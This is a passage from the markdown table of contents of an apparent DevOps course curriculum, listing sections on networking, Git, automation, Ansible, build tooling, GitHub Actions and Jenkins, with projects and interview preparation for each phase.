  - [19. Security Implementation Summary](#19-security-implementation-summary)
  - [20. Performance Optimization](#20-performance-optimization)
  - [21. Cost Analysis (Indicative AWS Lab/Prod Pricing Context)](#21-cost-analysis-indicative-aws-labprod-pricing-context)
  - [22. Production Deployment Strategy](#22-production-deployment-strategy)
  - [23. Final Deliverables](#23-final-deliverables)
  - [24. Interview Discussion (Talking Points for This Project)](#24-interview-discussion-talking-points-for-this-project)
- [Phase 01 (Part 7) — Practical Exercises and Interview Preparation](#phase-01-part-7-practical-exercises-and-interview-preparation)
  - [1.23 Hands-On Practical Exercises (Section H)](#123-hands-on-practical-exercises-section-h)
    - [Beginner Exercises](#beginner-exercises)
    - [Intermediate Exercises](#intermediate-exercises)
    - [Advanced Exercises](#advanced-exercises)
  - [1.24 Interview Preparation (Section I)](#124-interview-preparation-section-i)
    - [Fundamental Questions](#fundamental-questions)
    - [Intermediate Questions](#intermediate-questions)
    - [Advanced & Security Questions](#advanced-security-questions)
    - [Scenario-Based & Production Troubleshooting Questions](#scenario-based-production-troubleshooting-questions)
    - [Architecture Design Question](#architecture-design-question)
- [Phase 01 Summary, Checkpoints, and Handoff to Phase 02](#phase-01-summary-checkpoints-and-handoff-to-phase-02)
  - [Topics Covered (All 20 of 20 Completed)](#topics-covered-all-20-of-20-completed)
  - [Teaching Standard Checklist (A–I)](#teaching-standard-checklist-ai)
  - [Project Deliverables Summary](#project-deliverables-summary)
  - [Ready for Next Phase](#ready-for-next-phase)
- [Phase 02 — Computer Networking for Software and AI Engineers](#phase-02-computer-networking-for-software-and-ai-engineers)
  - [2.1 OSI Model and TCP/IP Model (Topics 1–2)](#21-osi-model-and-tcpip-model-topics-12)
    - [A. Fundamentals](#a-fundamentals-8)
    - [B. Layered Mapping & Encapsulation Architecture](#b-layered-mapping-encapsulation-architecture)
  - [2.2 IPv4, IPv6, Subnetting, and CIDR (Topics 3–4)](#22-ipv4-ipv6-subnetting-and-cidr-topics-34)
    - [A. IPv4 vs. IPv6](#a-ipv4-vs-ipv6)
    - [B. CIDR (Classless Inter-Domain Routing) Cheat Sheet](#b-cidr-classless-inter-domain-routing-cheat-sheet)
  - [2.3 DNS — Domain Name System (Topic 5)](#23-dns-domain-name-system-topic-5)
    - [A. Resolution Sequence Diagram](#a-resolution-sequence-diagram)
    - [B. Essential Record Types](#b-essential-record-types)
  - [2.4 DHCP, ARP, and IP Routing (Topics 6–8)](#24-dhcp-arp-and-ip-routing-topics-68)
    - [A. DHCP (Dynamic Host Configuration Protocol — UDP 67/68)](#a-dhcp-dynamic-host-configuration-protocol-udp-6768)
    - [B. ARP (Address Resolution Protocol — L2/L3 Bridge)](#b-arp-address-resolution-protocol-l2l3-bridge)
    - [C. Routing & Longest-Prefix Match](#c-routing-longest-prefix-match)
- [Phase 02 (Part 2) — TCP/UDP, HTTP/1.1–3, TLS 1.3, Sockets, and NAT](#phase-02-part-2-tcpudp-http113-tls-13-sockets-and-nat)
  - [2.5 TCP vs. UDP (Topic 9)](#25-tcp-vs-udp-topic-9)
    - [A. Fundamentals & Comparison](#a-fundamentals-comparison)
    - [B. TCP Three-Way Handshake & Teardown](#b-tcp-three-way-handshake-teardown)
  - [2.6 HTTP, HTTPS, HTTP/2, and HTTP/3 (Topic 10)](#26-http-https-http2-and-http3-topic-10)
    - [A. Protocol Evolution](#a-protocol-evolution)
  - [2.7 TLS/SSL and Public Key Infrastructure (Topic 11)](#27-tlsssl-and-public-key-infrastructure-topic-11)
    - [A. TLS 1.3 Handshake (OpenSSL 3.5 LTS Baseline)](#a-tls-13-handshake-openssl-35-lts-baseline)
  - [2.8 Ports, Sockets, `epoll`, and NAT (Topics 12–13)](#28-ports-sockets-epoll-and-nat-topics-1213)
    - [A. Ports & Socket Tuples](#a-ports-socket-tuples)
    - [B. Linux Socket Architecture & High Concurrency (`epoll`)](#b-linux-socket-architecture-high-concurrency-epoll)
    - [C. NAT — Network Address Translation (Topic 13)](#c-nat-network-address-translation-topic-13)
- [Phase 02 (Part 3) — Firewalls, Reverse Proxies, Load Balancing, VPNs, and Diagnostics](#phase-02-part-3-firewalls-reverse-proxies-load-balancing-vpns-and-diagnostics)
  - [2.9 Firewalls: `nftables` and `ufw` (Topic 14)](#29-firewalls-nftables-and-ufw-topic-14)
    - [A. Modern Linux Packet Filtering Architecture](#a-modern-linux-packet-filtering-architecture)
  - [2.10 Reverse Proxies and Load Balancing (Topics 15–16)](#210-reverse-proxies-and-load-balancing-topics-1516)
    - [A. Forward Proxy vs. Reverse Proxy](#a-forward-proxy-vs-reverse-proxy)
    - [B. Load Balancing Algorithms & Health Checks](#b-load-balancing-algorithms-health-checks)
  - [2.11 VPNs: WireGuard, OpenVPN, and IPsec (Topic 17)](#211-vpns-wireguard-openvpn-and-ipsec-topic-17)
  - [2.12 Network Troubleshooting & Essential CLI Toolkit (Topics 18–20)](#212-network-troubleshooting-essential-cli-toolkit-topics-1820)
    - [B. Layered Network Triage Flowchart](#b-layered-network-triage-flowchart)
    - [C. High-Signal CLI Commands (Topics 19–20)](#c-high-signal-cli-commands-topics-1920)
- [Phase 02 (Part 4) — Industry Application, Trade-Offs, and Production Best Practices](#phase-02-part-4-industry-application-trade-offs-and-production-best-practices)
  - [2.13 Industry-Level Application (Section D)](#213-industry-level-application-section-d)
  - [2.14 Comprehensive Trade-Off Analyses (Section E)](#214-comprehensive-trade-off-analyses-section-e)
    - [E.1 Reverse Proxy / Edge Selection: Nginx vs. HAProxy vs. Envoy vs. Caddy](#e1-reverse-proxy-edge-selection-nginx-vs-haproxy-vs-envoy-vs-caddy)
    - [E.2 Edge TLS Termination vs. End-to-End TLS / mTLS](#e2-edge-tls-termination-vs-end-to-end-tls-mtls)
    - [E.3 Firewalling: `nftables` vs. `ufw` vs. Cloud Security Groups](#e3-firewalling-nftables-vs-ufw-vs-cloud-security-groups)
    - [E.4 HTTP/2 vs. HTTP/3 (QUIC)](#e4-http2-vs-http3-quic)
  - [2.15 Production Best Practices Checklist (Section G)](#215-production-best-practices-checklist-section-g)
    - [Security](#security-1)
    - [Performance, Reliability & Cost](#performance-reliability-cost)
- [Phase 02 (Part 5) — Industry Project 02: NexusFlow Edge Gateway (Nginx 1.30 + Spring Boot 4.2)](#phase-02-part-5-industry-project-02-nexusflow-edge-gateway-nginx-130-spring-boot-42)
  - [1. Business Scenario](#1-business-scenario-1)
  - [2. Business Problem](#2-business-problem-1)
  - [3. Project Objectives](#3-project-objectives-1)
  - [4. Functional Requirements](#4-functional-requirements-1)
  - [5. Non-Functional Requirements](#5-non-functional-requirements-1)
  - [6. Technology Selection](#6-technology-selection-1)
  - [7. Architecture Diagram](#7-architecture-diagram-1)
  - [8. Architecture Explanation](#8-architecture-explanation-1)
  - [9. Infrastructure Requirements](#9-infrastructure-requirements-1)
  - [10. Complete Folder Structure](#10-complete-folder-structure-1)
  - [11. Installation Instructions (Ubuntu 26.04 / 24.04 Lab VM)](#11-installation-instructions-ubuntu-2604-2404-lab-vm-1)
  - [12. Complete Source Code & 13. Configuration Files](#12-complete-source-code-13-configuration-files)
  - [14. Step-by-Step Implementation & 15. Execution Commands](#14-step-by-step-implementation-15-execution-commands)
  - [16. Testing and Validation](#16-testing-and-validation-1)
  - [17. Failure Simulation Drills](#17-failure-simulation-drills-1)
  - [18. Troubleshooting](#18-troubleshooting)
  - [19. Security Implementation](#19-security-implementation)
  - [20. Performance Optimization](#20-performance-optimization-1)
  - [21. Cost Analysis](#21-cost-analysis)
  - [22. Production Deployment Strategy](#22-production-deployment-strategy-1)
  - [23. Final Deliverables](#23-final-deliverables-1)
  - [24. Interview Discussion](#24-interview-discussion)
- [Phase 02 (Part 6) — Practical Exercises and Interview Preparation](#phase-02-part-6-practical-exercises-and-interview-preparation)
  - [2.16 Hands-On Practical Exercises (Section H)](#216-hands-on-practical-exercises-section-h)
    - [Beginner Exercises](#beginner-exercises-1)
    - [Intermediate Exercises](#intermediate-exercises-1)
    - [Advanced Exercises](#advanced-exercises-1)
  - [2.17 Interview Preparation (Section I)](#217-interview-preparation-section-i)
    - [Fundamental Questions](#fundamental-questions-1)
    - [Intermediate Questions](#intermediate-questions-1)
    - [Advanced & Security Questions](#advanced-security-questions-1)
    - [Scenario-Based & Troubleshooting Questions](#scenario-based-troubleshooting-questions)
    - [Architecture Design Question](#architecture-design-question-1)
- [Phase 02 Summary, Checkpoints, and Handoff to Phase 03](#phase-02-summary-checkpoints-and-handoff-to-phase-03)
  - [Topics Covered (All 20 of 20 Completed)](#topics-covered-all-20-of-20-completed-1)
  - [Teaching Standard Checklist (A–I)](#teaching-standard-checklist-ai-1)
  - [Project 02 Deliverables](#project-02-deliverables)
  - [Ready for Next Phase](#ready-for-next-phase-1)
- [Phase 03 — Git, GitHub and Professional Development Workflows](#phase-03-git-github-and-professional-development-workflows)
  - [3.1 Git Architecture and Internals (Topics 1–2)](#31-git-architecture-and-internals-topics-12)
    - [A. Fundamentals](#a-fundamentals-9)
    - [B. Internal Object Store & `.git/` Architecture](#b-internal-object-store-git-architecture)
    - [C. Inspecting Git Internals Live](#c-inspecting-git-internals-live)
  - [3.2 Working Directory, Staging Area, and Commits (Topics 3–4)](#32-working-directory-staging-area-and-commits-topics-34)
    - [A. Why the Staging Area (`index`) Exists](#a-why-the-staging-area-index-exists)
    - [C. Atomic Commits, Conventional Commits 1.0 & Commit Signing](#c-atomic-commits-conventional-commits-10-commit-signing)
- [Phase 03 (Part 2) — Branching, Merging, Rebasing, Cherry-Picking, Conflicts, and Tags](#phase-03-part-2-branching-merging-rebasing-cherry-picking-conflicts-and-tags)
  - [3.3 Branching and Merging (Topics 5–6)](#33-branching-and-merging-topics-56)
    - [A. Branches Are Just 41-Byte Ref Pointers](#a-branches-are-just-41-byte-ref-pointers)
  - [3.4 Rebasing & Cherry-Picking (Topics 7–8)](#34-rebasing-cherry-picking-topics-78)
    - [A. Rebase — Rewriting Your Feature Base](#a-rebase-rewriting-your-feature-base)
    - [B. Cherry-Picking (Targeted Hotfix Backports)](#b-cherry-picking-targeted-hotfix-backports)
  - [3.5 Conflict Resolution & Recovery (Topic 9)](#35-conflict-resolution-recovery-topic-9)
  - [3.6 Git Tags (Topic 10)](#36-git-tags-topic-10)
- [Phase 03 (Part 3) — Branching Strategies, PRs, Rulesets, Hooks, SemVer, and GitHub Actions Intro](#phase-03-part-3-branching-strategies-prs-rulesets-hooks-semver-and-github-actions-intro)
  - [3.7 GitFlow vs. Trunk-Based Development (Topics 11–12)](#37-gitflow-vs-trunk-based-development-topics-1112)
  - [3.8 Pull Requests & Code Reviews (Topics 13–14)](#38-pull-requests-code-reviews-topics-1314)
  - [3.9 GitHub Repository Rulesets & Administration (Topics 15 & 19)](#39-github-repository-rulesets-administration-topics-15-19)
  - [3.10 Git Hooks (Topic 16)](#310-git-hooks-topic-16)
  - [3.11 Semantic Versioning 2.0.0 & Release Management (Topics 17–18)](#311-semantic-versioning-200-release-management-topics-1718)
  - [3.12 Introduction to GitHub Actions (Topic 20 — Bridge to Phase 07)](#312-introduction-to-github-actions-topic-20-bridge-to-phase-07)
- [Phase 03 (Part 4) — Industry Application, Trade-Offs, and Production Best Practices](#phase-03-part-4-industry-application-trade-offs-and-production-best-practices)
  - [3.13 Industry-Level Application (Section D)](#313-industry-level-application-section-d)
  - [3.14 Comprehensive Trade-Off Analyses (Section E)](#314-comprehensive-trade-off-analyses-section-e)
    - [E.1 Branching Models: Trunk-Based Development vs. GitHub Flow vs. GitFlow](#e1-branching-models-trunk-based-development-vs-github-flow-vs-gitflow)
    - [E.2 Merge Strategy: Squash vs. Merge Commit (`--no-ff`) vs. Rebase](#e2-merge-strategy-squash-vs-merge-commit-no-ff-vs-rebase)
    - [E.3 Monorepo vs. Polyrepo](#e3-monorepo-vs-polyrepo)
    - [E.4 Client-Side Hooks vs. Server-Side CI / Rulesets](#e4-client-side-hooks-vs-server-side-ci-rulesets)
  - [3.15 Production Best Practices Checklist (Section G)](#315-production-best-practices-checklist-section-g)
- [Phase 03 (Part 5) — Industry Project 03: NexusFlow Professional GitHub Team Workflow](#phase-03-part-5-industry-project-03-nexusflow-professional-github-team-workflow)
  - [1. Business Scenario](#1-business-scenario-2)
  - [2. Business Problem](#2-business-problem-2)
  - [3. Project Objectives](#3-project-objectives-2)
  - [4. Functional Requirements](#4-functional-requirements-2)
  - [5. Non-Functional Requirements](#5-non-functional-requirements-2)
  - [6. Technology Selection](#6-technology-selection-2)
  - [7. Architecture Diagram](#7-architecture-diagram-2)
  - [8. Architecture Explanation](#8-architecture-explanation-2)
  - [9. Infrastructure Requirements](#9-infrastructure-requirements-2)
  - [10. Complete Folder Structure](#10-complete-folder-structure-2)
  - [11. Installation Instructions](#11-installation-instructions)
  - [12. Complete Source Code & 13. Configuration Files](#12-complete-source-code-13-configuration-files-1)
  - [14. Step-by-Step Implementation & 15. Execution Commands](#14-step-by-step-implementation-15-execution-commands-1)
  - [16. Testing and Validation](#16-testing-and-validation-2)
  - [17. Failure Simulation Drills](#17-failure-simulation-drills-2)
  - [18. Troubleshooting](#18-troubleshooting-1)
  - [19. Security Implementation](#19-security-implementation-1)
  - [20. Performance Optimization](#20-performance-optimization-2)
  - [21. Cost Analysis](#21-cost-analysis-1)
  - [22. Production Deployment Strategy](#22-production-deployment-strategy-2)
  - [23. Final Deliverables](#23-final-deliverables-2)
  - [24. Interview Discussion](#24-interview-discussion-1)
- [Phase 03 (Part 6) — Practical Exercises and Interview Preparation](#phase-03-part-6-practical-exercises-and-interview-preparation)
  - [3.16 Hands-On Practical Exercises (Section H)](#316-hands-on-practical-exercises-section-h)
    - [Beginner Exercises](#beginner-exercises-2)
    - [Intermediate Exercises](#intermediate-exercises-2)
    - [Advanced Exercises](#advanced-exercises-2)
  - [3.17 Interview Preparation (Section I)](#317-interview-preparation-section-i)
    - [Fundamental Questions](#fundamental-questions-2)
    - [Intermediate Questions](#intermediate-questions-2)
    - [Advanced & Security Questions](#advanced-security-questions-2)
    - [Scenario-Based & Troubleshooting Questions](#scenario-based-troubleshooting-questions-1)
    - [Architecture Design Question](#architecture-design-question-2)
- [Phase 03 Summary, Checkpoints, and Handoff to Phase 04](#phase-03-summary-checkpoints-and-handoff-to-phase-04)
  - [Topics Covered (All 20 of 20 Completed)](#topics-covered-all-20-of-20-completed-2)
  - [Teaching Standard Checklist (A–I)](#teaching-standard-checklist-ai-2)
  - [Project 03 Deliverables](#project-03-deliverables)
  - [Ready for Next Phase](#ready-for-next-phase-2)
- [Phase 04 — Bash, Python and Infrastructure Automation](#phase-04-bash-python-and-infrastructure-automation)
  - [4.1 Bash Scripting Deep Dive (Topics 1–10)](#41-bash-scripting-deep-dive-topics-110)
    - [A. Fundamentals](#a-fundamentals-10)
    - [B. Variables, Parameter Expansion, Operators, and Conditions (Topics 2–4)](#b-variables-parameter-expansion-operators-and-conditions-topics-24)
    - [C. Loops, Functions, Arrays, and File Operations (Topics 5–8)](#c-loops-functions-arrays-and-file-operations-topics-58)
    - [D. Error Handling, Traps, and Exit Codes (Topics 9–10)](#d-error-handling-traps-and-exit-codes-topics-910)
- [Phase 04 (Part 2) — Process Automation, Log Management, and Scheduled Execution](#phase-04-part-2-process-automation-log-management-and-scheduled-execution)
  - [4.2 Process Automation (Topic 11)](#42-process-automation-topic-11)
  - [4.3 Log Management & Structured Automation Logs (Topic 12)](#43-log-management-structured-automation-logs-topic-12)
  - [4.4 Cron & `systemd` Timer Automation + Dead-Man's Switch (Topic 13)](#44-cron-systemd-timer-automation-dead-mans-switch-topic-13)
- [Phase 04 (Part 3) — Python for DevOps, REST APIs, JSON/YAML, Backups, and Monitoring](#phase-04-part-3-python-for-devops-rest-apis-jsonyaml-backups-and-monitoring)
  - [4.5 Python Scripting for DevOps (Topic 14)](#45-python-scripting-for-devops-topic-14)
    - [A. Modern Python Ecosystem (`uv` `0.13.x`, `ruff` `0.17.8`, Python `3.14` / `3.13`)](#a-modern-python-ecosystem-uv-013x-ruff-0178-python-314-313)
  - [4.6 REST API Automation with Retries & Backoff (Topic 15)](#46-rest-api-automation-with-retries-backoff-topic-15)
  - [4.7 JSON, TOML, and YAML Processing (Topic 16)](#47-json-toml-and-yaml-processing-topic-16)
  - [4.8 System Health Checks, Backup Automation, and Monitoring Scripts (Topics 17–19)](#48-system-health-checks-backup-automation-and-monitoring-scripts-topics-1719)
    - [The 3-2-1-1-0 Backup Rule (Industry Gold Standard)](#the-3-2-1-1-0-backup-rule-industry-gold-standard)
- [Phase 04 (Part 4) — Automation Best Practices, Industry Context, and Trade-Offs](#phase-04-part-4-automation-best-practices-industry-context-and-trade-offs)
  - [4.9 Automation Best Practices (Topic 20)](#49-automation-best-practices-topic-20)
  - [4.10 Industry-Level Application (Section D)](#410-industry-level-application-section-d)
  - [4.11 Trade-Off Analyses (Section E)](#411-trade-off-analyses-section-e)
    - [E.1 Bash vs. Python vs. Go vs. Ansible](#e1-bash-vs-python-vs-go-vs-ansible)
    - [E.2 `uv` vs. `pip`/`venv` vs. `Poetry`](#e2-uv-vs-pipvenv-vs-poetry)
  - [4.12 Production Best Practices Checklist (Section G)](#412-production-best-practices-checklist-section-g)
- [Phase 04 (Part 5) — Industry Project 04: NexusFlow Automated Server Maintenance & Backup Toolkit](#phase-04-part-5-industry-project-04-nexusflow-automated-server-maintenance-backup-toolkit)
  - [1. Business Scenario](#1-business-scenario-3)
  - [2. Business Problem](#2-business-problem-3)
  - [3. Project Objectives](#3-project-objectives-3)
  - [4. Functional Requirements](#4-functional-requirements-3)
  - [5. Non-Functional Requirements](#5-non-functional-requirements-3)
  - [6. Technology Selection](#6-technology-selection-3)
  - [7. Architecture Diagram](#7-architecture-diagram-3)
  - [8. Architecture Explanation](#8-architecture-explanation-3)
  - [9. Infrastructure Requirements](#9-infrastructure-requirements-3)
  - [10. Complete Folder Structure](#10-complete-folder-structure-3)
  - [11. Installation & 12–13. Source/Config Summary](#11-installation-1213-sourceconfig-summary)
  - [14. Step-by-Step Implementation & 15. Execution Commands](#14-step-by-step-implementation-15-execution-commands-2)
  - [16. Testing and Validation](#16-testing-and-validation-3)
  - [17. Failure Simulation Drills](#17-failure-simulation-drills-3)
  - [18. Troubleshooting](#18-troubleshooting-2)
  - [19. Security Implementation](#19-security-implementation-2)
  - [20. Performance Optimization](#20-performance-optimization-3)
  - [21. Cost Analysis](#21-cost-analysis-2)
  - [22. Production Deployment Strategy](#22-production-deployment-strategy-3)
  - [23. Final Deliverables & 24. Interview Discussion](#23-final-deliverables-24-interview-discussion)
- [Phase 04 (Part 6) — Practical Exercises and Interview Preparation](#phase-04-part-6-practical-exercises-and-interview-preparation)
  - [4.13 Hands-On Practical Exercises (Section H)](#413-hands-on-practical-exercises-section-h)
    - [Beginner Exercises](#beginner-exercises-3)
    - [Intermediate Exercises](#intermediate-exercises-3)
    - [Advanced Exercises](#advanced-exercises-3)
  - [4.14 Interview Preparation (Section I)](#414-interview-preparation-section-i)
    - [Fundamental Questions](#fundamental-questions-3)
    - [Intermediate Questions](#intermediate-questions-3)
    - [Advanced & Scenario-Based Questions](#advanced-scenario-based-questions)
- [Phase 04 Summary, Checkpoints, and Handoff to Phase 05](#phase-04-summary-checkpoints-and-handoff-to-phase-05)
  - [Topics Covered (All 20 of 20 Completed)](#topics-covered-all-20-of-20-completed-3)
  - [Project 04 Deliverables](#project-04-deliverables)
  - [Ready for Next Phase](#ready-for-next-phase-3)
- [Phase 05 — Ansible and Configuration Management](#phase-05-ansible-and-configuration-management)
  - [5.1 Configuration Management & Ansible Architecture (Topics 1–6)](#51-configuration-management-ansible-architecture-topics-16)
    - [A. Fundamentals](#a-fundamentals-11)
    - [B. Agentless Execution Architecture Diagram](#b-agentless-execution-architecture-diagram)
  - [5.2 Inventories, Ad-Hoc Commands, and Modules (Topics 7–9)](#52-inventories-ad-hoc-commands-and-modules-topics-79)
- [Phase 05 (Part 2) — Playbooks, Variables, Conditions, Loops, Templates, and Handlers](#phase-05-part-2-playbooks-variables-conditions-loops-templates-and-handlers)
  - [5.3 Playbooks, Tasks, and Variable Precedence (Topics 10–12)](#53-playbooks-tasks-and-variable-precedence-topics-1012)
  - [5.4 Conditions, Loops, Jinja2 Templates, and Handlers (Topics 13–16)](#54-conditions-loops-jinja2-templates-and-handlers-topics-1316)
- [Phase 05 (Part 3) — Roles, Vault, Dynamic Inventory, Galaxy, Molecule, and Production Ops](#phase-05-part-3-roles-vault-dynamic-inventory-galaxy-molecule-and-production-ops)
  - [5.5 Reusable Roles (Topic 17)](#55-reusable-roles-topic-17)
  - [5.6 Ansible Vault (Topic 18)](#56-ansible-vault-topic-18)
  - [5.7 Dynamic Inventory & Ansible Galaxy (Topics 19–20)](#57-dynamic-inventory-ansible-galaxy-topics-1920)
  - [5.8 Molecule Testing & Production Practices (Topics 21–22)](#58-molecule-testing-production-practices-topics-2122)
- [Phase 05 (Part 4) — Industry Application, Trade-Offs, and Best Practices](#phase-05-part-4-industry-application-trade-offs-and-best-practices)
  - [5.9 Industry-Level Application (Section D)](#59-industry-level-application-section-d)
  - [5.10 Trade-Off Analyses (Section E)](#510-trade-off-analyses-section-e)
    - [Ansible vs. Terraform vs. Puppet/Chef vs. Immutable Images (`Packer` / `bootc`)](#ansible-vs-terraform-vs-puppetchef-vs-immutable-images-packer-bootc)
  - [5.11 Production Best Practices Checklist (Section G)](#511-production-best-practices-checklist-section-g)
- [Phase 05 (Part 5) — Industry Project 05: NexusFlow Multi-Node Ansible Fleet Automation](#phase-05-part-5-industry-project-05-nexusflow-multi-node-ansible-fleet-automation)
  - [1. Business Scenario & 2. Problem](#1-business-scenario-2-problem)
  - [3. Objectives & 4. Functional Requirements](#3-objectives-4-functional-requirements)
  - [5. Non-Functional Requirements & 6. Technology Selection](#5-non-functional-requirements-6-technology-selection)
  - [7. Architecture Diagram & 8. Explanation](#7-architecture-diagram-8-explanation)
  - [9. Infrastructure & 10. Folder Structure](#9-infrastructure-10-folder-structure)
  - [11–15. Install, Source & Execution](#1115-install-source-execution)
  - [16. Testing and Validation](#16-testing-and-validation-4)
  - [17. Failure Simulation & 18. Troubleshooting](#17-failure-simulation-18-troubleshooting)
  - [19–22. Security, Performance, Cost & Production Deployment](#1922-security-performance-cost-production-deployment)
  - [23. Final Deliverables & 24. Interview Discussion](#23-final-deliverables-24-interview-discussion-1)
- [Phase 05 (Part 6) — Practical Exercises and Interview Preparation](#phase-05-part-6-practical-exercises-and-interview-preparation)
  - [5.12 Hands-On Practical Exercises (Section H)](#512-hands-on-practical-exercises-section-h)
  - [5.13 Interview Preparation (Section I)](#513-interview-preparation-section-i)
- [Phase 05 Summary, Checkpoints, and Handoff to Phase 06](#phase-05-summary-checkpoints-and-handoff-to-phase-06)
- [Phase 06 — Build Automation and Application Testing Infrastructure](#phase-06-build-automation-and-application-testing-infrastructure)
  - [6.1 Build Automation Fundamentals & Maven Architecture (Topics 1–8)](#61-build-automation-fundamentals-maven-architecture-topics-18)
    - [A. Fundamentals](#a-fundamentals-12)
    - [B. Maven Lifecycles & Reactor Flow](#b-maven-lifecycles-reactor-flow)
  - [6.2 Gradle 9.9.4 Fundamentals & Build Optimization (Topics 9–10)](#62-gradle-994-fundamentals-build-optimization-topics-910)
- [Phase 06 (Part 2) — Testing Pyramid, Coverage, SonarQube, Security Scanning, and Artifacts](#phase-06-part-2-testing-pyramid-coverage-sonarqube-security-scanning-and-artifacts)
  - [6.3 JUnit 6, TestNG, Integration Testing, and API Testing (Topics 11–14)](#63-junit-6-testng-integration-testing-and-api-testing-topics-1114)
  - [6.4 Coverage, SonarQube, Static Analysis, and SCA (Topics 15–18)](#64-coverage-sonarqube-static-analysis-and-sca-topics-1518)
  - [6.5 Artifact Repositories & Build Reproducibility (Topics 19–20)](#65-artifact-repositories-build-reproducibility-topics-1920)
- [Phase 06 (Part 3) — Industry Application, Trade-Offs, and Best Practices](#phase-06-part-3-industry-application-trade-offs-and-best-practices)
  - [6.6 Industry-Level Application (Section D)](#66-industry-level-application-section-d)
  - [6.7 Trade-Off Analyses (Section E)](#67-trade-off-analyses-section-e)
    - [Maven 3.9/3.10 vs. Gradle 9.9](#maven-39310-vs-gradle-99)
  - [6.8 Production Best Practices Checklist (Section G)](#68-production-best-practices-checklist-section-g)
- [Phase 06 (Part 4) — Industry Project 06: NexusFlow Multi-Module Build & Testing System](#phase-06-part-4-industry-project-06-nexusflow-multi-module-build-testing-system)
  - [1–2. Business Scenario & Problem](#12-business-scenario-problem)
  - [3–6. Objectives, Requirements & Technology Selection](#36-objectives-requirements-technology-selection)
  - [7–8. Architecture Diagram](#78-architecture-diagram)
  - [9–15. Layout, Installation & Execution](#915-layout-installation-execution)
  - [16. Testing & Validation](#16-testing-validation)
  - [17–24. Failures, Security, Cost, Deployment & Interview Talking Points](#1724-failures-security-cost-deployment-interview-talking-points)
- [Phase 06 (Part 5) — Practical Exercises and Interview Preparation](#phase-06-part-5-practical-exercises-and-interview-preparation)
  - [6.9 Practical Exercises (Section H)](#69-practical-exercises-section-h)
  - [6.10 Interview Preparation (Section I)](#610-interview-preparation-section-i)
- [Phase 06 Summary, Checkpoints, and Handoff to Phase 07](#phase-06-summary-checkpoints-and-handoff-to-phase-07)
- [Phase 07 — GitHub Actions: Complete CI/CD Engineering](#phase-07-github-actions-complete-cicd-engineering)
  - [7.1 Subsection A — GitHub Actions Fundamentals](#71-subsection-a-github-actions-fundamentals)
    - [A. Architecture & Execution Lifecycle](#a-architecture-execution-lifecycle)
    - [B. Runners: GitHub-Hosted vs. Self-Hosted](#b-runners-github-hosted-vs-self-hosted)
    - [C. Environment Variables, Contexts, Expressions, and Workflow Commands](#c-environment-variables-contexts-expressions-and-workflow-commands)
- [Phase 07 (Part 2) — Subsection B: Workflow Triggers & Security Implications](#phase-07-part-2-subsection-b-workflow-triggers-security-implications)
  - [7.2 Complete Trigger Matrix](#72-complete-trigger-matrix)
    - [The "Pwn Request" Exploit (`pull_request_target` + Checkout)](#the-pwn-request-exploit-pull_request_target-checkout)
    - [Branch, Path, Tag Filters & Conditionals](#branch-path-tag-filters-conditionals)
- [Phase 07 (Part 3) — Subsection C: Advanced Workflow Engineering](#phase-07-part-3-subsection-c-advanced-workflow-engineering)
  - [7.3 DAGs, Matrices, Dynamic Matrices, and Outputs](#73-dags-matrices-dynamic-matrices-and-outputs)
  - [7.4 Reusable Workflows vs. Composite, JavaScript, and Docker Actions](#74-reusable-workflows-vs-composite-javascript-and-docker-actions)
- [Phase 07 (Part 4) — Subsection D: CI for Java, Python/FastAPI, React/Angular, and AI/ML](#phase-07-part-4-subsection-d-ci-for-java-pythonfastapi-reactangular-and-aiml)
  - [7.5 Four Stack-Specific CI Blueprints](#75-four-stack-specific-ci-blueprints)
- [Phase 07 (Part 5) — Subsection E: GitHub Actions and Docker](#phase-07-part-5-subsection-e-github-actions-and-docker)
  - [7.6 Container Supply-Chain Pipeline (Buildx → Scan → SBOM → Sign → Attest)](#76-container-supply-chain-pipeline-buildx-scan-sbom-sign-attest)
- [Phase 07 (Part 6) — Subsections F & G: GitHub Actions with AWS and Kubernetes](#phase-07-part-6-subsections-f-g-github-actions-with-aws-and-kubernetes)
  - [7.7 Subsection F — AWS OIDC Federation (Zero Long-Lived Keys!)](#77-subsection-f-aws-oidc-federation-zero-long-lived-keys)
  - [7.8 Subsection G — GitHub Actions & Kubernetes / GitOps](#78-subsection-g-github-actions-kubernetes-gitops)
- [Phase 07 (Part 7) — Subsection H: GitHub Actions Security Hardening](#phase-07-part-7-subsection-h-github-actions-security-hardening)
  - [7.9 Enterprise Security Checklist (Every Control Explained)](#79-enterprise-security-checklist-every-control-explained)
- [Phase 07 (Part 8) — Subsection I: GitHub Actions vs. Jenkins](#phase-07-part-8-subsection-i-github-actions-vs-jenkins)
  - [7.10 Eleven-Dimension Enterprise Comparison](#710-eleven-dimension-enterprise-comparison)
  - [When to Choose Which — Or Both Together!](#when-to-choose-which-or-both-together)
- [Phase 07 (Part 9) — All 8 Practical Projects Guide (`projects/phase-07-github-actions/`)](#phase-07-part-9-all-8-practical-projects-guide-projectsphase-07-github-actions)
  - [7.11 Portfolio Matrix (All 8 Required Projects)](#711-portfolio-matrix-all-8-required-projects)
    - [Enterprise Promotion Flow (Project 08)](#enterprise-promotion-flow-project-08)
    - [Verification & Testing Notes](#verification-testing-notes)
- [Phase 07 (Part 10) — Practical Exercises and Interview Preparation](#phase-07-part-10-practical-exercises-and-interview-preparation)
  - [7.12 Hands-On Exercises (Section H)](#712-hands-on-exercises-section-h)
  - [7.13 Interview Preparation (Section I)](#713-interview-preparation-section-i)
- [Phase 07 Summary, Checkpoints, and Handoff to Phase 08](#phase-07-summary-checkpoints-and-handoff-to-phase-08)
- [Phase 08 — Jenkins and Enterprise CI/CD Engineering](#phase-08-jenkins-and-enterprise-cicd-engineering)
  - [8.1 Jenkins Architecture: Controller & Distributed Agents (Topics 1–4, 15)](#81-jenkins-architecture-controller-distributed-agents-topics-14-15)
  - [8.2 Declarative vs. Scripted Pipelines & Core Concepts (Topics 5–10, 13–14)](#82-declarative-vs-scripted-pipelines-core-concepts-topics-510-1314)
- [Phase 08 (Part 2) — Shared Libraries, Credentials, Security, Docker, Kubernetes & Hybrid CI/CD](#phase-08-part-2-shared-libraries-credentials-security-docker-kubernetes-hybrid-cicd)
  - [8.3 Credentials & Shared Libraries (Topics 11–12)](#83-credentials-shared-libraries-topics-1112)
  - [8.4 Pipeline Security & Enterprise Design (Topics 16, 20)](#84-pipeline-security-enterprise-design-topics-16-20)
  - [8.5 Jenkins + Docker, Kubernetes & Hybrid GitHub Actions (Topics 17–19)](#85-jenkins-docker-kubernetes-hybrid-github-actions-topics-1719)
